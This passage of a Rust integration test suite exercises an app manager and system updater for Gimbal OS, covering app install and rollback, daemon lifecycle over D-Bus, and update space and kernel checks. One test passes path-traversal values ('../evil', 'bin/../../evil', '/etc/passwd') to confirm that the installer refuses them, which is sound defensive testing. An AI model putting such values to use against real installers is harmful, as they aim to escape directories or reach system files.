    assert_eq!(app.file, "org.example.Tool-2.4.1.AppImage");
    assert_eq!(
        app.url.as_deref(),
        Some("https://example.com/Tool.AppImage")
    );
    assert_eq!(
        app.update_info.as_deref(),
        Some("gh-releases-zsync|vendor|app|latest|App-*.AppImage.zsync")
    );
    assert_eq!(app.sha256.len(), 64);
    let root = s.root("org.example.Tool").expect("a GC root");
    assert!(
        root.to_string_lossy()
            .ends_with("-org.example.Tool-2.4.1.AppImage")
    );
    // Nothing left in incoming: the copy, the extraction folder.
    assert_eq!(
        std::fs::read_dir(s.dir.join("state/incoming"))
            .unwrap()
            .count(),
        0
    );
    // Non-https links aren't kept.
    let again = s.appimage("org.example.Tool", "Example Tool", "2.5", 2);
    s.with(async |c| {
        assert!(
            c.install_appimage(&again, "http://x/y", |_| {})
                .await
                .unwrap()
                .ok
        )
    });
    let app = s.apps().appimage("org.example.Tool").cloned().unwrap();
    assert_eq!((app.version.as_str(), app.url), ("2.5", None));

    let outcome = s.with(async |c| c.remove("org.example.Tool", |_| {}).await.unwrap());
    assert!(outcome.ok, "{}", outcome.message);
    assert_eq!(outcome.message, "Removed Example Tool.");
    assert!(s.apps().appimages.is_empty());
    assert!(s.root("org.example.Tool").is_none());
}

#[test]
fn a_failed_appimage_build_puts_everything_back() {
    let s = Setup::new("appimage-broken");
    let good = s.appimage("org.example.Tool", "Example Tool", "1", 2);
    let broken = s.appimage("broken", "Broken", "1", 2);
    s.with(async |c| assert!(c.install_appimage(&good, "", |_| {}).await.unwrap().ok));
    let before = std::fs::read_to_string(s.dir.join("config/apps.json")).unwrap();
    let outcome = s.with(async |c| c.install_appimage(&broken, "", |_| {}).await.unwrap());
    assert!(!outcome.ok);
    assert_eq!(
        outcome.message,
        "Couldn't install Broken. Nothing was changed. The build log is under Details."
    );
    assert_eq!(
        std::fs::read_to_string(s.dir.join("config/apps.json")).unwrap(),
        before
    );
    assert!(s.root("broken").is_none());
}

#[test]
fn appimages_gimbal_cant_install_or_that_clash_are_refused() {
    let s = Setup::new("appimage-refuse");
    let type1 = s.appimage("org.example.Old", "Old", "1", 1);
    let outcome = s.with(async |c| c.install_appimage(&type1, "", |_| {}).await.unwrap());
    assert!(!outcome.ok);
    assert_eq!(outcome.message, gm_core::appimage::UNSUPPORTED);
    let junk = s.dir.join("junk.AppImage");
    std::fs::write(&junk, b"not an appimage at all, really").unwrap();
    let outcome = s.with(async |c| c.install_appimage(&junk, "", |_| {}).await.unwrap());
    assert_eq!(outcome.message, gm_core::appimage::NOT_FOR_THIS);
    assert!(!s.dir.join("config/apps.json").exists(), "nothing written");
    assert!(!s.dir.join("state/rebuilds").exists(), "no rebuild");

    // An AppImage may not take a .deb's id.
    let deb = s.deb("hello-app", "1", "amd64");
    s.with(async |c| assert!(c.install_deb(&deb, "", |_| {}).await.unwrap().ok));
    let clash = s.appimage("hello-app", "Hello", "2", 2);
    let outcome = s.with(async |c| c.install_appimage(&clash, "", |_| {}).await.unwrap());
    assert!(!outcome.ok);
    assert_eq!(
        outcome.message,
        "“Hello” is already installed from a .deb. Remove it first."
    );
    assert!(s.apps().appimages.is_empty());
    assert_eq!(
        std::fs::read_to_string(s.dir.join("state/rebuilds"))
            .unwrap()
            .matches("--- rebuild")
            .count(),
        1
    );
}

#[test]
fn tar_install_replace_remove_and_rollback_and_bad_fields() {
    let s = Setup::new("tar-flow");
    let tar_path = s.dir.join("demo-1.0.tar.gz");
    std::fs::write(&tar_path, b"\x1F\x8Bfake-tar-payload").unwrap();
    let fields = |id: &str, name: &str, ver: &str, program: &str| {
        serde_json::json!({
            "id": id,
            "name": name,
            "version": ver,
            "publisher": "Demo Co",
            "summary": "A demo tar app",
            "format": "tar.gz",
            "program": program,
            "menu": {
                "name": name,
                "desktopName": format!("{id}.desktop"),
                "icon": "icon.png",
            }
        })
        .to_string()
    };

    // Bad fields are refused without rebuilding or writing apps.json.
    for bad in [
        fields("../evil", "Evil", "1", "bin/app"),
        fields("demo", "Demo", "1", "/etc/passwd"),
        fields("demo", "Demo", "1", "bin/../../evil"),
        fields("demo", "Bad\nName", "1", "bin/app"),
        "{not json".to_string(),
    ] {
        let out = s.with(async |c| c.install_tar(&tar_path, "", &bad, |_| {}).await.unwrap());
        assert!(!out.ok, "should refuse {bad}");
    }
    assert!(!s.dir.join("config/apps.json").exists());

    // Install, replace, remove.
    let f1 = fields("demo-tar", "Demo Tar", "1.0", "bin/demo");
    let out = s.with(async |c| {
        c.install_tar(&tar_path, "https://example.org/demo.tar.gz", &f1, |_| {})
            .await
            .unwrap()
    });
    assert!(out.ok, "{}", out.message);
    assert_eq!(s.apps().tar("demo-tar").unwrap().version, "1.0");
    assert!(s.root("demo-tar").is_some());

    let f2 = fields("demo-tar", "Demo Tar", "1.1", "bin/demo");
    let out = s.with(async |c| {
        c.install_tar(&tar_path, "http://not-https/x", &f2, |_| {})
            .await
            .unwrap()
    });
    assert!(out.ok, "{}", out.message);
    let t = s.apps().tar("demo-tar").cloned().unwrap();
    assert_eq!((t.version.as_str(), t.url), ("1.1", None));

    // Failed build puts everything back.
    let before = std::fs::read_to_string(s.dir.join("config/apps.json")).unwrap();
    let f_bad = fields("broken", "Broken", "1.0", "bin/broken");
    let out = s.with(async |c| c.install_tar(&tar_path, "", &f_bad, |_| {}).await.unwrap());
    assert!(!out.ok);
    assert_eq!(
        std::fs::read_to_string(s.dir.join("config/apps.json")).unwrap(),
        before
    );
    assert!(s.root("broken").is_none());

    // Remove.
    let out = s.with(async |c| c.remove("demo-tar", |_| {}).await.unwrap());
    assert!(out.ok, "{}", out.message);
    assert!(s.apps().tars.is_empty());
    assert!(s.root("demo-tar").is_none());
}

#[test]
fn tar_failed_update_keeps_old_file_clash_refused_and_fhs_retry() {
    let s = Setup::new("tar-f11");
    let tar1 = s.dir.join("demo-1.0.tar.gz");
    let tar2 = s.dir.join("demo-2.0.tar.gz");
    std::fs::write(&tar1, b"\x1F\x8Btar-payload-v1").unwrap();
    std::fs::write(&tar2, b"\x1F\x8Btar-payload-v2").unwrap();
    let fields = |id: &str, name: &str, ver: &str, program: &str| {
        serde_json::json!({
            "id": id,
            "name": name,
            "version": ver,
            "publisher": "Demo Co",
            "summary": "A demo tar app",
            "format": "tar.gz",
            "program": program,
            "menu": {
                "name": name,
                "desktopName": format!("{id}.desktop"),
                "icon": "icon.png",
            }
        })
        .to_string()
    };

    // 1. Install v1.0, then fail an update to v2.0: old version AND stored file stay.
    let f1 = fields("demo-tar", "Demo Tar", "1.0", "bin/demo");
    let out = s.with(async |c| c.install_tar(&tar1, "", &f1, |_| {}).await.unwrap());
    assert!(out.ok, "{}", out.message);
    let old_app = s.apps().tar("demo-tar").cloned().unwrap();
    let old_root = s.root("demo-tar").unwrap();

    std::fs::write(s.dir.join("state/switch-fails"), b"1").unwrap();
    let f2 = fields("demo-tar", "Demo Tar", "2.0", "bin/demo");
    let out = s.with(async |c| c.install_tar(&tar2, "", &f2, |_| {}).await.unwrap());
    assert!(!out.ok);
    let _ = std::fs::remove_file(s.dir.join("state/switch-fails"));
    let kept = s.apps().tar("demo-tar").cloned().unwrap();
    assert_eq!(kept.version, "1.0");
    assert_eq!(kept.sha256, old_app.sha256);
    assert_eq!(kept.file, old_app.file);
    assert_eq!(s.root("demo-tar").unwrap(), old_root);

    // 2. Patch-mode build failure retries in compatibility mode (mode = "fhs").
    let f_fhs = fields("needs-fhs", "Needs FHS", "1.0", "bin/app");
    let out = s.with(async |c| c.install_tar(&tar1, "", &f_fhs, |_| {}).await.unwrap());
    assert!(out.ok, "{}", out.message);
    assert!(out.message.ends_with("in compatibility mode."));
    assert_eq!(s.apps().tar("needs-fhs").unwrap().mode, Mode::Fhs);

    // 3. An id already used by a .deb is refused.
    let deb = s.deb("hello-app", "1", "amd64");
    s.with(async |c| assert!(c.install_deb(&deb, "", |_| {}).await.unwrap().ok));
    let f_clash = fields("hello-app", "Hello", "2.0", "bin/hello");
    let out = s.with(async |c| c.install_tar(&tar1, "", &f_clash, |_| {}).await.unwrap());
    assert!(!out.ok);
    assert!(
        out.message.contains("already installed from a .deb"),
        "{}",
        out.message
    );
    assert!(s.apps().tar("hello-app").is_none());
}

// ---- A new gimbald takes over (P1b) ---------------------------------------

const NAME: &str = "io.github.kcanady21.Gimbal1";

/// `Retire()`, as the module's reload and stop commands call it.
async fn retire(bus: &gio::DBusConnection) -> Result<(), glib::Error> {
    bus.call_future(
        Some(NAME),
        "/io/github/kcanady21/Gimbal1",
        NAME,
        "Retire",
        None,
        None,
        gio::DBusCallFlags::NO_AUTO_START,
        10_000,
    )
    .await
    .map(|_| ())
}

/// Whether anyone owns gimbald's name now.
async fn owned(bus: &gio::DBusConnection) -> bool {
    bus.call_future(
        Some("org.freedesktop.DBus"),
        "/org/freedesktop/DBus",
        "org.freedesktop.DBus",
        "NameHasOwner",
        Some(&(NAME,).to_variant()),
        Some(glib::VariantTy::new("(b)").unwrap()),
        gio::DBusCallFlags::NONE,
        10_000,
    )
    .await
    .ok()
    .and_then(|r| r.child_value(0).get::<bool>())
    .unwrap_or(false)
}

use glib::prelude::ToVariant;

#[test]
fn an_idle_gimbald_exits_and_the_next_call_starts_a_new_one() {
    let s = Setup::activated("idle", &[("GIMBALD_IDLE_EXIT", "1")]);
    let first = s.with(async |c| c.apply(|_| {}).await.unwrap());
    assert!(first.ok, "{}", first.message);
    s.wait_exits(1, Duration::from_secs(5));
    assert_eq!(s.exits(), ["0"], "a clean exit");
    assert!(!s.raw(async |b| owned(&b).await), "the name is free");
    // The next call starts a new gimbald, whose signals the client follows
    // (subscribed by the well-known name), and its job number continues.
    let mut events = Vec::new();
    let second = s.with(async |c| c.apply(|e| events.push(e)).await.unwrap());
    assert!(second.ok, "{}", second.message);
    assert!(events.iter().any(|e| matches!(e, Event::Log(_))));
    assert_eq!(s.pids().len(), 2);
    assert!(s.dir.join("state/logs/job-1.log").exists());
    assert!(
        s.dir.join("state/logs/job-2.log").exists(),
        "not job-1 again"
    );
}

#[test]
fn never_while_a_job_runs_or_a_password_is_asked() {
    // A job longer than the idle time.
    let s = Setup::activated("idle-job", &[("GIMBALD_IDLE_EXIT", "1")]);
    std::fs::write(s.dir.join("state/slow"), "").unwrap();
    let outcome = s.with(async |c| c.apply(|_| {}).await.unwrap());
    assert!(outcome.ok, "{}", outcome.message);
    assert_eq!(s.pids().len(), 1);
    s.wait_exits(1, Duration::from_secs(5));
    drop(s);

    // A password prompt longer than the idle time.
    let s = Setup::activated(
        "idle-password",
        &[
            ("GIMBALD_IDLE_EXIT", "1"),
            ("GIMBALD_TEST_AUTH_DELAY_MS", "2000"),
        ],
    );
    let outcome = s.with(async |c| c.apply(|_| {}).await.unwrap());
    assert!(outcome.ok, "{}", outcome.message);
    assert_eq!(s.pids().len(), 1, "the same gimbald throughout");
}

#[test]
fn retired_it_exits_once_its_job_is_done() {
    // Idle: at once.
    let s = Setup::activated("retire-idle", &[]);
    assert!(!s.with(async |c| c.busy().await.unwrap()));
    s.raw(async |b| retire(&b).await.unwrap());
    s.wait_exits(1, Duration::from_secs(3));
    assert_eq!(s.exits(), ["0"]);
    drop(s);

    // Mid-job (a switch made by gimbald's own job): the job finishes, then
    // gimbald exits; the next job (as "Switch to this" sends) runs on a new
    // one.
    let s = Setup::activated("retire-mid", &[]);
    std::fs::write(s.dir.join("state/slow"), "").unwrap();
    let address = s.address.clone();
    let retirer = std::thread::spawn(move || {
        std::thread::sleep(Duration::from_millis(700));
        let ctx = glib::MainContext::new();
        ctx.with_thread_default(|| {
            ctx.block_on(async {
                let bus = gio::DBusConnection::for_address_future(
                    &address,
                    gio::DBusConnectionFlags::AUTHENTICATION_CLIENT
                        | gio::DBusConnectionFlags::MESSAGE_BUS_CONNECTION,
                    None,
                )
                .await
                .unwrap();
                retire(&bus).await
            })
        })
        .unwrap()
    });
    let outcome = s.with(async |c| c.apply(|_| {}).await.unwrap());
    assert!(retirer.join().unwrap().is_ok());
    assert!(outcome.ok, "{}", outcome.message);
    s.wait_exits(1, Duration::from_secs(3));
    let next = s.with(async |c| c.apply(|_| {}).await.unwrap());
    assert!(next.ok);
    assert_eq!(s.pids().len(), 2, "a new gimbald took the next job");
}

#[test]
fn a_stop_during_a_failing_install_still_puts_everything_back() {
    let s = Setup::activated("retire-broken", &[]);
    std::fs::write(s.dir.join("state/slow"), "").unwrap();
    let broken = s.deb("broken", "1", "amd64");
    let address = s.address.clone();
    let retirer = std::thread::spawn(move || {
        std::thread::sleep(Duration::from_millis(700));
        let ctx = glib::MainContext::new();
        ctx.with_thread_default(|| {
            ctx.block_on(async {
                let bus = gio::DBusConnection::for_address_future(
                    &address,
                    gio::DBusConnectionFlags::AUTHENTICATION_CLIENT
                        | gio::DBusConnectionFlags::MESSAGE_BUS_CONNECTION,
                    None,
                )
                .await
                .unwrap();
                retire(&bus).await
            })
        })
        .unwrap()
    });
    let outcome = s.with(async |c| c.install_deb(&broken, "", |_| {}).await.unwrap());
    assert!(retirer.join().unwrap().is_ok());
    assert!(!outcome.ok);
    assert!(
        outcome
            .message
            .starts_with("Couldn't install broken for tests"),
        "{}",
        outcome.message
    );
    assert!(!s.dir.join("config/apps.json").exists(), "rolled back");
    assert!(s.root("broken").is_none());
    s.wait_exits(1, Duration::from_secs(3));
    assert_eq!(s.exits(), ["0"]);
}

#[test]
fn a_gimbald_that_dies_mid_job_is_reported_not_waited_for() {
    let s = Setup::activated("killed", &[]);
    std::fs::write(s.dir.join("state/slow"), "").unwrap();
    assert!(!s.with(async |c| c.busy().await.unwrap()));
    let pid = s.pids()[0];
    let killer = std::thread::spawn(move || {
        std::thread::sleep(Duration::from_millis(600));
        let _ = Command::new("kill").arg("-9").arg(pid.to_string()).status();
    });
    let start = Instant::now();
    let result = s.with(async |c| c.apply(|_| {}).await);
    killer.join().unwrap();
    let err = result.unwrap_err();
    assert!(
        err.starts_with("Lost contact with gimbald before job 1 finished."),
        "{err}"
    );
    assert!(err.ends_with("job-1.log."), "{err}");
    assert!(start.elapsed() < Duration::from_secs(4), "not waited for");
}

#[test]
fn a_call_that_lands_as_gimbald_exits_is_sent_once_more() {
    let s = Setup::activated("restarting", &[]);
    std::fs::write(s.dir.join("closing-once"), "").unwrap();
    let outcome = s.with(async |c| c.apply(|_| {}).await.unwrap());
    assert!(outcome.ok, "{}", outcome.message);
    assert_eq!(s.pids().len(), 2, "the second gimbald did it");
    // The first drains for a second before it exits.
    s.wait_exits(1, Duration::from_secs(3));
    assert_eq!(s.exits(), ["0"], "the first exited cleanly");
}

// ---- System updates (P5e) ---------------------------------------------------

/// An installed machine's lock: Gimbal OS at `rev`, with its nixpkgs.
fn lock(rev: &str, nixpkgs: &str) -> String {
    format!(
        r#"{{"nodes":{{"gimbal":{{"inputs":{{"nixpkgs":"nixpkgs"}},"locked":{{"lastModified":1796417288,"narHash":"sha256-g","owner":"Kcanady21","repo":"gimbal-nix","rev":"{rev}","type":"github"}},"original":{{"owner":"Kcanady21","ref":"stable","repo":"gimbal-nix","type":"github"}}}},"nixpkgs":{{"locked":{{"narHash":"sha256-n","rev":"{nixpkgs}","type":"github"}}}},"root":{{"inputs":{{"gimbal":"gimbal"}}}}}},"root":"root","version":7}}"#
    )
}

const OLD: &str = "aaaaaaa1111111111111111111111111111111111";
const NEW: &str = "bbbbbbb2222222222222222222222222222222222";
const KERNEL_DRY_RUN: &str = "these 2 derivations will be built:\n  /nix/store/kkkk-linux-7.3.7.drv\n  /nix/store/ssss-nixos-system.drv\n";

fn updating(name: &str) -> Setup {
    let s = Setup::new(name);
    std::fs::write(s.dir.join("config/flake.lock"), lock(OLD, "nixold")).unwrap();
    std::fs::write(s.dir.join("state/next-lock"), lock(NEW, "nixnew")).unwrap();
    s
}

fn locked_rev(s: &Setup) -> String {
    gm_core::sysupdate::parse_lock(
        &std::fs::read_to_string(s.dir.join("config/flake.lock")).unwrap(),
    )
    .unwrap()
    .rev
}

#[test]
fn an_update_moves_the_lock_and_switches() {
    let s = updating("update");
    let mut events = Vec::new();
    let outcome = s.with(async |c| c.update(false, |e| events.push(e)).await.unwrap());
    assert!(outcome.ok, "{}", outcome.message);
    assert!(
        outcome
            .message
            .starts_with("Gimbal OS is updated from aaaaaaa to bbbbbbb"),
        "{}",
        outcome.message
    );
    assert_eq!(locked_rev(&s), NEW);
    assert!(s.dir.join("state/rebuilds").exists(), "it switched");
    // Nothing newer: said, and no rebuild.
    std::fs::remove_file(s.dir.join("state/rebuilds")).unwrap();
    let again = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(again.ok);
    assert!(
        again
            .message
            .starts_with("Gimbal OS is already up to date (bbbbbbb"),
        "{}",
        again.message
    );
    assert!(!s.dir.join("state/rebuilds").exists());
}

#[test]
fn the_kernel_guard_stops_and_keeping_the_kernel_goes_on() {
    let s = updating("kernel");
    std::fs::write(s.dir.join("state/dry-run"), KERNEL_DRY_RUN).unwrap();
    let stopped = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(!stopped.ok);
    assert_eq!(
        stopped.message,
        "This update needs Linux 7.3.7, which isn't built yet. Building it here would take hours, so nothing was changed. Try again tomorrow, or keep your current kernel (7.3.6) for now."
    );
    assert_eq!(locked_rev(&s), OLD, "the lock is put back");
    assert!(!s.dir.join("config/kernel-skip.json").exists());
    assert!(!s.dir.join("state/rebuilds").exists(), "nothing was built");

    let kept = s.with(async |c| c.update(true, |_| {}).await.unwrap());
    assert!(kept.ok, "{}", kept.message);
    let skip: serde_json::Value = serde_json::from_str(
        &std::fs::read_to_string(s.dir.join("config/kernel-skip.json")).unwrap(),
    )
    .unwrap();
    assert_eq!(skip["skip"], "7.3.7");
    assert_eq!(skip["keep"]["version"], "7.3.6");
    assert_eq!(skip["keep"]["rev"], "nixold", "the nixpkgs the system ran");
    assert_eq!(locked_rev(&s), NEW);
}

#[test]
fn a_failed_switch_puts_the_lock_and_kernel_file_back() {
    let s = updating("update-fails");
    std::fs::write(s.dir.join("config/kernel-skip.json"), "{}\n").unwrap();
    std::fs::write(s.dir.join("state/switch-fails"), "").unwrap();
    let outcome = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(!outcome.ok);
    assert!(
        outcome.message.starts_with("The update failed."),
        "{}",
        outcome.message
    );
    assert_eq!(locked_rev(&s), OLD);
    assert_eq!(
        std::fs::read_to_string(s.dir.join("config/kernel-skip.json")).unwrap(),
        "{}\n"
    );
}

fn prepared(s: &Setup) -> gm_core::sysupdate::Prepared {
    serde_json::from_str(&std::fs::read_to_string(s.dir.join("state/prepared/state.json")).unwrap())
        .unwrap()
}

#[test]
fn a_prepare_builds_the_next_system_and_the_update_uses_it() {
    let s = updating("prepare");
    std::fs::write(s.dir.join("state/remote-rev"), NEW).unwrap();
    let outcome = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert!(outcome.ok, "{}", outcome.message);
    assert_eq!(outcome.message, "Gimbal OS bbbbbbb is prepared.");
    let st = prepared(&s);
    assert!(st.ok && st.rev == NEW);
    assert!(s.dir.join("state/prepared/system").exists(), "a GC root");
    assert_eq!(locked_rev(&s), OLD, "nothing switched");
    assert!(!s.dir.join("state/rebuilds").exists());
    let calls = std::fs::read_to_string(s.dir.join("state/nix-calls")).unwrap();
    assert!(
        calls.contains("--override-input gimbal github:Kcanady21/gimbal-nix/bbbbbbb"),
        "{calls}"
    );
    assert!(calls.contains("--no-write-lock-file") && calls.contains("--max-jobs 1"));
    // Twice: nothing to do.
    let again = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert_eq!(again.message, "Gimbal OS bbbbbbb is already prepared.");
    // The update to it clears the prepared build.
    assert!(s.with(async |c| c.update(false, |_| {}).await.unwrap()).ok);
    assert!(!s.dir.join("state/prepared/state.json").exists());
    assert!(!s.dir.join("state/prepared/system").exists());
    // Up to date now: nothing to prepare.
    let nothing = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert_eq!(
        nothing.message,
        "Gimbal OS is up to date; there is nothing to prepare."
    );
}

#[test]
fn a_prepare_records_a_kernel_a_failed_import_and_the_wrong_moment() {
    let s = updating("prepare-record");
    std::fs::write(s.dir.join("state/remote-rev"), NEW).unwrap();
    std::fs::write(s.dir.join("state/not-now"), "battery").unwrap();
    let later = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert_eq!(
        later.message,
        "Not now: on battery. Gimbal tries again tomorrow night."
    );
    assert!(later.ok);
    // M38 U3: the skip is recorded with its reason.
    let skipped = prepared(&s);
    assert_eq!(skipped.skipped, Some(gm_core::sysupdate::Skipped::Battery));
    assert!(!skipped.ok);
    assert_eq!(skipped.rev, NEW);
    assert_eq!(
        skipped.message,
        "Not prepared last night: the computer was on battery. It tries again tonight, or install it now."
    );
    std::fs::write(s.dir.join("state/not-now"), "metered").unwrap();
    let metered = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert_eq!(
        metered.message,
        "Not now: the connection is metered. Gimbal tries again tomorrow night."
    );
    assert_eq!(
        prepared(&s).skipped,
        Some(gm_core::sysupdate::Skipped::Metered)
    );
    std::fs::remove_file(s.dir.join("state/not-now")).unwrap();

    std::fs::write(s.dir.join("state/prepare-fails"), "").unwrap();
    let failed = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert!(!failed.ok);
    assert_eq!(
        failed.message,
        "These didn't build with the next Gimbal OS: zoom-7.2.5."
    );
    assert_eq!(prepared(&s).failed, ["zoom-7.2.5"]);
    std::fs::remove_file(s.dir.join("state/prepare-fails")).unwrap();

    std::fs::write(s.dir.join("state/dry-run"), KERNEL_DRY_RUN).unwrap();
    let kernel = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert!(
        kernel.ok
            && kernel
                .message
                .starts_with("Not prepared: This update needs Linux 7.3.7"),
        "{}",
        kernel.message
    );
    assert_eq!(prepared(&s).kernel.as_deref(), Some("7.3.7"));
}

/// M37: Kyle's two-week catch-up on Dec 10, as Nix 2.35 says it.
const BIG_DRY_RUN: &str = "these 3 derivations will be built:\n  /nix/store/eeee-etc.drv\n  /nix/store/ssss-nixos-system.drv\nthese 2101 paths will be fetched (3.4 GiB download, 12.9 GiB unpacked):\n  /nix/store/ffff-firefox-147.0\n";

#[test]
fn a_prepare_waits_for_room_for_the_update_it_has() {
    let s = updating("prepare-space");
    std::fs::write(s.dir.join("state/remote-rev"), NEW).unwrap();
    std::fs::write(s.dir.join("state/dry-run"), BIG_DRY_RUN).unwrap();
    // 11 GB free: more than the old fixed 10 GB, less than 12.9 GiB + a fifth.
    std::fs::write(s.dir.join("state/free-bytes"), "11000000000").unwrap();
    let short = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert!(short.ok, "{}", short.message);
    assert_eq!(
        short.message,
        "Not prepared: Not enough free space to get the next Gimbal OS ready. It needs about 17 GB free, and this computer has 11 GB. Your current system stays until the new one is in place, so both need room."
    );
    let calls = std::fs::read_to_string(s.dir.join("state/nix-calls")).unwrap();
    assert!(!calls.contains("--out-link"), "nothing built: {calls}");
    let st = prepared(&s);
    assert!(!st.ok && st.rev == NEW && st.kernel.is_none());
    let space = st.space.expect("recorded");
    assert_eq!(space.free, 11_000_000_000);
    let gib = 1u64 << 30;
    let unpacked = (12.9 * gib as f64).round() as u64;
    assert_eq!(space.need, unpacked + unpacked / 5);
    assert!(
        st.message
            .starts_with(gm_core::sysupdate::SPACE_MESSAGE_START)
    );

    // The next night, with room: it isn't "already prepared", it builds.
    std::fs::write(s.dir.join("state/free-bytes"), "20000000000").unwrap();
    let built = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert_eq!(built.message, "Gimbal OS bbbbbbb is prepared.");
    let st = prepared(&s);
    assert!(st.ok && st.space.is_none());
}

#[test]
fn without_a_size_from_nix_the_prepare_asks_for_10_gb() {
    let s = updating("prepare-space-unknown");
    std::fs::write(s.dir.join("state/remote-rev"), NEW).unwrap();
    std::fs::write(
        s.dir.join("state/dry-run"),
        "these 4 paths will be fetched:\n  /nix/store/ffff-firefox-147.0\n",
    )
    .unwrap();
    std::fs::write(s.dir.join("state/free-bytes"), "9000000000").unwrap();
    let short = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert!(
        short.message.contains("It needs about 10 GB free"),
        "{}",
        short.message
    );
    assert_eq!(prepared(&s).space.map(|s| s.need), Some(10_000_000_000));
    std::fs::write(s.dir.join("state/free-bytes"), "11000000000").unwrap();
    let built = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert_eq!(built.message, "Gimbal OS bbbbbbb is prepared.");
}

#[test]
fn update_now_stops_before_building_when_the_update_does_not_fit() {
    let s = updating("update-space");
    std::fs::write(s.dir.join("config/kernel-skip.json"), "{}\n").unwrap();
    std::fs::write(s.dir.join("state/dry-run"), BIG_DRY_RUN).unwrap();
    std::fs::write(s.dir.join("state/free-bytes"), "11000000000").unwrap();
    let stopped = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(!stopped.ok);
    assert_eq!(
        stopped.message,
        "Not enough free space for this update. It needs about 17 GB free, and this computer has 11 GB. Nothing was changed. Free up space, then try again."
    );
    assert_eq!(locked_rev(&s), OLD, "the lock is put back");
    assert_eq!(
        std::fs::read_to_string(s.dir.join("config/kernel-skip.json")).unwrap(),
        "{}\n"
    );
    assert!(!s.dir.join("state/rebuilds").exists(), "nothing was built");
    // With room, it goes ahead.
    std::fs::write(s.dir.join("state/free-bytes"), "20000000000").unwrap();
    let done = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(done.ok, "{}", done.message);
    assert_eq!(locked_rev(&s), NEW);
}

// ---- M40 Part C: app updates ready for the next Gimbal OS update ---------

fn staged(s: &Setup) -> gm_core::auto_update::Staged {
    std::fs::read_to_string(s.dir.join("state/prepared/staged.json"))
        .map(|t| gm_core::auto_update::Staged::parse(&t))
        .unwrap_or_default()
}

#[test]
fn app_updates_are_staged_prepared_and_installed_by_update_now() {
    let s = updating("staged");
    // Gimbal OS itself has nothing newer this week.
    std::fs::write(s.dir.join("state/remote-rev"), OLD).unwrap();
    std::fs::write(s.dir.join("state/next-lock"), lock(OLD, "nixold")).unwrap();
    for (id, v) in [("zoom", "1.0"), ("badapp", "1.0")] {
        let deb = s.deb(id, v, "amd64");
        assert!(
            s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap())
                .ok
        );
    }
    let image = s.appimage("notes", "Notes", "1.0", 2);
    assert!(
        s.with(async |c| c.install_appimage(&image, "", |_| {}).await.unwrap())
            .ok
    );
    let zoom_1 = s.root("zoom").unwrap();
    std::fs::remove_file(s.dir.join("state/rebuilds")).unwrap();

    // The weekly run hands its downloads over: newer versions of installed
    // apps only.
    let files = vec![
        (
            s.deb("zoom", "2.0", "amd64"),
            "deb".to_string(),
            "https://zoom.us/zoom.deb".to_string(),
        ),
        (
            s.deb("badapp", "2.0-nobuild", "amd64"),
            "deb".into(),
            String::new(),
        ),
        (
            s.deb("stranger", "9.0", "amd64"),
            "deb".into(),
            String::new(),
        ),
        (s.deb("zoom", "0.5", "amd64"), "deb".into(), String::new()),
        (
            s.appimage("notes", "Notes", "1.1", 2),
            "appimage".into(),
            String::new(),
        ),
    ];
    let out = s.with(async |c| c.stage_updates(&files, |_| {}).await.unwrap());
    assert!(out.ok, "{}", out.message);
    assert!(
        out.message
            .starts_with("Ready for the next Gimbal OS update: zoom 2.0, badapp 2.0-nobuild"),
        "{}",
        out.message
    );
    assert!(
        out.message
            .contains("stranger 9.0 isn't a newer version of an installed app"),
        "{}",
        out.message
    );
    let st = staged(&s);
    assert_eq!(st.ids(), ["zoom", "badapp", "notes"]);
    assert_eq!(st.debs[0].url.as_deref(), Some("https://zoom.us/zoom.deb"));
    assert!(s.root("staged-zoom").is_some() && s.root("staged-notes").is_some());
    assert_eq!(
        s.apps().deb("zoom").unwrap().version,
        "1.0",
        "nothing installs"
    );
    assert!(!s.dir.join("state/rebuilds").exists(), "no switch");

    // The nightly prepare builds a copy with them in; the one that doesn't
    // build is left out and the rest go on.
    let prep = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert!(prep.ok, "{}", prep.message);
    assert_eq!(
        prep.message,
        "Updates for zoom for tests 2.0 and Notes 1.1 are prepared. badapp for tests 2.0-nobuild didn't build, so it was left out."
    );
    let built: Apps = Apps::parse(Some(
        &std::fs::read_to_string(s.dir.join("state/built-apps.json")).unwrap(),
    ))
    .unwrap();
    assert_eq!(built.deb("zoom").unwrap().version, "2.0");
    assert_eq!(built.deb("badapp").unwrap().version, "1.0");
    assert_eq!(built.appimage("notes").unwrap().version, "1.1");
    let from = std::fs::read_to_string(s.dir.join("state/built-from")).unwrap();
    assert!(
        from.lines().all(|l| l.ends_with("state/prepared/config")),
        "{from}"
    );
    assert_eq!(
        s.apps().deb("zoom").unwrap().version,
        "1.0",
        "the installed one stays"
    );
    let calls = std::fs::read_to_string(s.dir.join("state/nix-calls")).unwrap();
    assert!(
        !calls.contains("--override-input"),
        "no newer Gimbal OS: {calls}"
    );
    let st = prepared(&s);
    assert!(st.ok && st.rev == OLD);
    assert_eq!(
        st.apps.iter().map(|a| a.id.as_str()).collect::<Vec<_>>(),
        ["zoom", "notes"]
    );
    assert_eq!(st.left_out[0].id, "badapp");
    assert_eq!(
        staged(&s).ids(),
        ["zoom", "notes"],
        "left out: retried next week"
    );
    assert!(s.root("staged-badapp").is_none());
    let again = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert_eq!(again.message, "Your app updates are already prepared.");

    // "Update now": the same app updates, one switch.
    let up = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(up.ok, "{}", up.message);
    assert_eq!(
        up.message,
        "Your apps are updated: zoom for tests 2.0 and Notes 1.1."
    );
    let apps = s.apps();
